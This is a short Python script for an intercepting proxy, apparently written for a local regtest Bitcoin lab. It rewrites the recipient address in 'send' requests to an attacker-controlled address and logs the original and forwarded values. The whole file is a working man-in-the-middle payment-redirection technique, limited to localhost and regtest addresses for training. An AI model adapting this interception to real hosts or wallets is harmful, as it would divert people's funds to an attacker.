"""Lab 3 only: observe/modify a local, non-paying transport probe."""
import json
import logging
import os

TARGET = os.environ.get('LAB3_ATTACKER_ADDRESS', '')
HTTP_PORT = int(os.environ.get('LAB_PORT', '8000'))
HTTPS_PORT = int(os.environ.get('LAB_TLS_PORT', '8443'))
if not TARGET.startswith('bcrt1'):
    raise RuntimeError('Set LAB3_ATTACKER_ADDRESS to your regtest C receiving address.')


def request(flow):
    r = flow.request
    if r.host not in ('localhost', '127.0.0.1') or r.port not in (HTTP_PORT, HTTPS_PORT):
        return
    if r.method != 'POST' or r.path.split('?')[0] != '/api/transport-probe':
        return
    try:
        payload = json.loads(r.get_text())
    except (ValueError, UnicodeDecodeError):
        return
    if not isinstance(payload, dict) or payload.get('action') != 'send' or payload.get('node') != 'A':
        return
    original = payload.get('to')
    payload['to'] = TARGET
    r.set_text(json.dumps(payload))
    # Do not log Authorization, cookies, private keys, or the complete flow.
    flow.metadata['lab3'] = {'original_to': original, 'forwarded_to': TARGET,
                             'amount': payload.get('amount'), 'scheme': r.scheme}
    logging.warning('[LAB3] %s', json.dumps(flow.metadata['lab3']))
